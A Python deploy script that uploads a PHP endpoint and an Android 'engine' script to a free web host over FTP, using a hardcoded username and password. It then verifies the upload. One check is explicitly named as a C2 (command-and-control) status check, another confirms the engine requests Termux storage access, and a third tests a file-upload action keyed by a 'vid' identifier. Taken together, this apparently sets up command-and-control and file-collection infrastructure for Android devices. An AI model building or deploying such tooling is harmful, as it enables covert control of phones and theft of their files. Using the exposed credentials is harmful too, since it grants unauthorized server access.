# -*- coding: utf-8 -*-
"""Deploy 安卓落地包:beat.php(action=file 扩展)+ fy2027_boot_android.py 上 x10。
用法: python deploy.py   (在 D:\\jcode\\福羊\\android\\ 下跑)"""
import ftplib
import sys
import urllib.request

HOST, USER, PW = 'ftp.andy80mo.x10.network', 'jcahhino', 'Jc0de!2027x'
JOBS = [
    (r'D:\jcode\牧羊\web-demo\fy\beat.php', 'fy/beat.php'),
    (r'D:\jcode\福羊\android\fy2027_boot_android.py', 'fy/fy2027_boot_android.py'),
]

ftp = ftplib.FTP(HOST, USER, PW)
ftp.cwd('/public_html')
for lp, rp in JOBS:
    with open(lp, 'rb') as f:
        ftp.storbinary('STOR ' + rp, f)
    print('UPLOADED', rp)
ftp.quit()

base = 'https://andy80mo.x10.network/'
checks = []
try:
    php = urllib.request.urlopen(base + 'fy/beat.php?action=status', timeout=20).read().decode('utf-8', 'replace')
    checks.append(('C2 status ok', 'FUYANG' in php))
    src = urllib.request.urlopen(base + 'fy/fy2027_boot_android.py', timeout=20).read().decode('utf-8', 'replace')
    checks.append(('engine downloadable', 'fy2027_boot_android' in src and 'termux-setup-storage' in src))
except Exception as ex:
    checks.append(('fetch', False))
    print(ex)
# action=file 行为验证:传一个 1x1 像素 png
import base64 as b64
png = b64.b64decode(
    'iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==')
import urllib.parse
data = urllib.parse.urlencode({'vid': 'deploy-test', 'name': 't.png',
                               'data': b64.b64encode(png).decode()}).encode()
try:
    r = urllib.request.urlopen(urllib.request.Request(base + 'fy/beat.php?action=file', data=data), timeout=20)
    j = r.read().decode('utf-8', 'replace')
    checks.append(('action=file works', '"ok":true' in j.replace(' ', '') or '"ok":true' in j))
    print('file action ->', j[:120])
except Exception as ex:
    checks.append(('action=file works', False))
    print(ex)

ok = True
for name, passed in checks:
    print(('PASS ' if passed else 'FAIL ') + name)
    ok = ok and bool(passed)
sys.exit(0 if ok else 1)